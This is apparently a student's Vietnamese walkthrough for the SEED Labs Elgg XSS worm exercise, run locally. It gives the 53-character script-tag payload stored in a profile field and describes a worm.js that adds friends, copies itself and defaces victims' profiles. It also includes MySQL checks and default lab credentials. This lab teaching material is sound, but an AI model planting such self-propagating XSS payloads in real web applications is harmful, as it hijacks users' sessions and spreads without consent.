# Thực hành từng phần — lab SEED (`www.seed-server.com:8080`)

> **Có cần cổng 80 không?** Không. Đề bài không quy định cổng; chỉ cần đúng ứng dụng
> Elgg và hostname SEED. Lab publish **8080** để tránh filter/AV chặn hostname + cổng 80.
> URL thực hành: `http://www.seed-server.com:8080/`.
> Nếu giảng viên bắt buộc đúng URL không có cổng, mới cần thêm exception AV rồi đổi lại 80.

Trạng thái hiện tại (sau khi reset + seed):

| Tài khoản | GUID | Trạng thái |
| --- | --- | --- |
| `samy` | 59 | Đã có payload trong Brief Description |
| `alice` | 56 | Sạch |
| `boby` | 57 | Sạch |
| `charlie` | 58 | Sạch |

Mật khẩu: `seedsamy`, `seedalice`, `seedboby`, `seedcharlie` (lab SEED mặc định).

---

## Phần 0 — Kiểm tra môi trường (2 phút)

**Mục tiêu:** chắc chắn lab, web server worm và hosts đều sẵn sàng.

```powershell
# Lab SEED (thư mục riêng)
cd D:\Workplace\seed-server-lab
docker compose ps

# Ứng dụng trả 200
curl.exe -s -o NUL -w "seed=%{http_code}`n" http://www.seed-server.com:8080/

# Web server worm trả 200
curl.exe -s -o NUL -w "worm=%{http_code}`n" http://127.0.0.1:8000/worm.js
```

Kỳ vọng: `elgg-10.9.0.5` và `mysql-10.9.0.6` đang `Up`; `seed=200`; `worm=200`.

Nếu worm 200 nhưng nội dung không phải bản SEED, kiểm tra:

```powershell
curl.exe -s http://127.0.0.1:8000/worm.js | Select-String 'LAB_HOST|ATTACKER_GUID'
# phải thấy: LAB_HOST = "www.seed-server.com"; ATTACKER_GUID = 59
```

✅ **Checkpoint:** cả hai URL trả 200.

---

## Phần 1 — Brief Description và giới hạn 250 ký tự (5 phút)

**Mục tiêu:** chứng minh trường Brief Description bị giới hạn 250 ký tự, nên worm
self-contained không lọt; chỉ chèn được thẻ script ngắn trỏ file ngoài.

1. Mở `http://www.seed-server.com:8080/`, đăng nhập `samy / seedsamy`.
2. Vào **Edit profile** (`http://www.seed-server.com:8080/profile/samy/edit`).
3. Chỉ vào ô **Brief Description** — giá trị đang lưu là payload 53 ký tự do `seed.py` cài.
4. F12 → **Console**, gõ:

   ```js
   document.querySelector('[name=briefdescription]').maxLength
   ```

   → `250`.

5. Dán một chuỗi dài hơn 250 ký tự vào ô → ô chỉ nhận tối đa 250 ký tự.
   **Ctrl+Z** để hoàn tác (hoặc mở lại trang, **không bấm Save**).
6. Kiểm tra độ dài payload:

   ```js
   '<script src="http://127.0.0.1:8000/worm.js"></script>'.length
   ```

   → `53`.

**Cách nói:** “Brief Description giới hạn 250 ký tự. Một worm self-contained cần cả logic
kết bạn, sửa profile và sao chép payload — dài hơn 250 rất nhiều. Nên em chỉ chèn một thẻ
script 53 ký tự, trỏ tới file `worm.js` đặt trên web server bên ngoài.”

✅ **Checkpoint:** `maxLength = 250`; payload length = 53; samy vẫn còn payload sau khi
không lưu thay đổi.

> Nếu lỡ bấm Save làm mất payload: chạy lại `python experiments\worm_seed\tools\seed.py`.

---

## Phần 2 — Web server và nội dung `worm.js` (5 phút)

**Mục tiêu:** dựng web server bên ngoài và giải thích file worm.

Terminal A (giữ mở):

```powershell
cd D:\Workplace\XSS-WORM-ATMT\experiments\worm_seed\worm_payload
Get-ChildItem
python -m http.server 8000 --bind 127.0.0.1
```

- `Get-ChildItem` chỉ thấy `worm.js`.
- `--bind 127.0.0.1` chỉ máy này truy cập được.

Mở `http://127.0.0.1:8000/worm.js` trong Chrome → thấy mã JavaScript.

Mở `worm.js` trong VS Code/Notepad, chỉ:

- `LAB_HOST = "www.seed-server.com"` — guard, ngoài lab worm dừng.
- `ATTACKER_GUID = 59` — samy.
- `WORM_URL = "http://127.0.0.1:8000/worm.js"` — file thật ở server ngoài.
- `(a)` `action/friends/add?friend=59` — tự kết bạn.
- `(b)` `briefdescription = PAYLOAD` — chép payload sang nạn nhân.
- `(c)` `description = HACK_MSG` — đổi About me thành “Tài khoản này đã bị Hack bởi 23001913”.
- Poll `elgg` + `window.__wormRan` — chờ Elgg nạp xong, tránh POST trùng.

**Cách nói:** “Đây là web server bên ngoài origin Elgg. Khi nạn nhân mở hồ sơ chứa thẻ
script, trình duyệt nạn nhân tự tải file này và chạy dưới phiên đăng nhập của họ.”

✅ **Checkpoint:** `worm.js` 200; file có đủ 3 khối (a)(b)(c) và guard `LAB_HOST`.

---

## Phần 3 — Cài payload vào samy (1 phút)

```powershell
cd D:\Workplace\XSS-WORM-ATMT
python experiments\worm_seed\tools\seed.py
```

Kỳ vọng: `Brief Description chứa payload: CÓ`; `About me của samy bị đổi: KHÔNG`.

✅ **Checkpoint:** samy có payload, About me sạch.

---

## Phần 4 — Tấn công alice (5 phút)

**Mục tiêu:** chứng minh nạn nhân mở hồ sơ samy thì worm chạy và 3 hành động xảy ra.

1. Đăng xuất samy; đăng nhập `alice / seedalice`.
2. F12 → **Network**, tick **Disable cache**.
3. Mở `http://www.seed-server.com:8080/profile/samy`.
4. Network thấy `worm.js` → **200**.
5. Console gõ `window.__wormLab` → sau 2–3 giây thấy `{status: "done:200"}`.
6. Chờ 2–3 giây, bấm **F5**.
7. Kiểm tra hồ sơ alice:
   - **About me** = “Tài khoản này đã bị Hack bởi 23001913”.
   - **Friends** có **Samy** (`http://www.seed-server.com:8080/friends/alice`).
   - **Ctrl+U** (view source) → Ctrl+F `worm.js` → thấy
     `<script src="http://127.0.0.1:8000/worm.js"></script>`.

**Cách nói:** “Em đang là alice, mở hồ sơ samy. Network cho thấy trình duyệt alice tự tải
worm.js từ 127.0.0.1:8000. Worm chạy dưới phiên alice: kết bạn samy, chép payload vào
Brief Description, đổi About me. Hồ sơ alice giờ là điểm phát tán mới.”

✅ **Checkpoint:** worm.js 200; alice bị đổi cả 3 thứ.

---

## Phần 5 — Tự lan sang boby (5 phút)

**Mục tiêu:** mắt xích thứ 2 — chỉ cần xem hồ sơ đã nhiễm.

1. Đăng xuất alice; đăng nhập `boby / seedboby`.
2. **Không** mở hồ sơ samy; mở `http://www.seed-server.com:8080/profile/alice`.
3. Network: `worm.js` **200**.
4. Chờ 2–3 giây, F5.
5. Kiểm tra boby: About me bị đổi, Friends có **Samy**, Brief Description chứa payload.

**Cách nói:** “Boby chỉ mở hồ sơ alice — không mở hồ sơ gốc — nhưng worm vẫn chạy, vì
payload đã được alice sao chép sang. Đây là self-propagation.”

✅ **Checkpoint:** boby bị lây đủ 3 dấu hiệu.

---

## Phần 6 — Xác minh bằng MySQL (3 phút)

```powershell
docker exec mysql-10.9.0.6 mysql -useed -pdees elgg_seed -e "SELECT entity_guid,name,LEFT(value,60) AS v,access_id FROM elgg_annotations WHERE name LIKE 'profile:%' ORDER BY entity_guid,name; SELECT guid_one,guid_two FROM elgg_entity_relationships WHERE relationship='friend';" 2>$null
```

Kỳ vọng:

- `profile:briefdescription` của 56 (alice), 57 (boby), 59 (samy) chứa payload.
- `profile:description` của 56, 57 = “Tài khoản này đã bị Hack bởi 23001913”.
- Quan hệ `friend`: `56 59` và `57 59`.

> `-pdees` in warning “Using a password…” ra stderr; `2>$null` để ẩn, không ảnh hưởng kết quả.

✅ **Checkpoint:** thấy đủ annotation + quan hệ friend.

---

## Phần 7 — Khôi phục (2 phút)

```powershell
cd D:\Workplace\XSS-WORM-ATMT
python experiments\worm_seed\tools\reset.py
python experiments\worm_seed\tools\seed.py
```

Sau đó kiểm tra nhanh:

```powershell
docker exec mysql-10.9.0.6 mysql -useed -pdees elgg_seed -e "SELECT entity_guid,name,LEFT(value,40) FROM elgg_annotations WHERE name LIKE 'profile:%';" 2>$null
```

Kỳ vọng: chỉ còn `profile:briefdescription` của 59 (samy) với payload; alice/boby/charlie sạch.

✅ **Checkpoint:** samy có payload, 3 nạn nhân sạch — sẵn sàng quay lại từ Phần 4.

---

## Phần 8 — Quay video: map 4 yêu cầu

| Yêu cầu của thầy | Quay ở phần |
| --- | --- |
| 1. Khai thác Brief Description bị giới hạn 250 | Phần 1 |
| 2. Tạo web server chứa file `.js` | Phần 2 |
| 3. Nội dung file `worm.js` | Phần 2 |
| 4. Quá trình tấn công (3 hành động + tự lan) | Phần 4 + 5 |

Lưu ý khi quay:

- URL dùng `http://www.seed-server.com:8080/` (giải thích ngắn: lab publish 8080 để tránh
  filter cổng 80; vẫn là hostname SEED).
- Không quay `.env`, mật khẩu, token, cookie.
- Bấm **Ctrl+F5** trước mỗi cảnh; bật **Disable cache** trong Network.
- Kết thúc bằng Phần 6 (DB) và Phần 7 (reset) để chứng minh khôi phục.

---

## Bắt đầu từ đâu?

Làm **Phần 0 + Phần 1** trước. Xong báo mình kết quả (`maxLength` và `payload length`),
mình kiểm tra rồi hướng dẫn tiếp Phần 2.
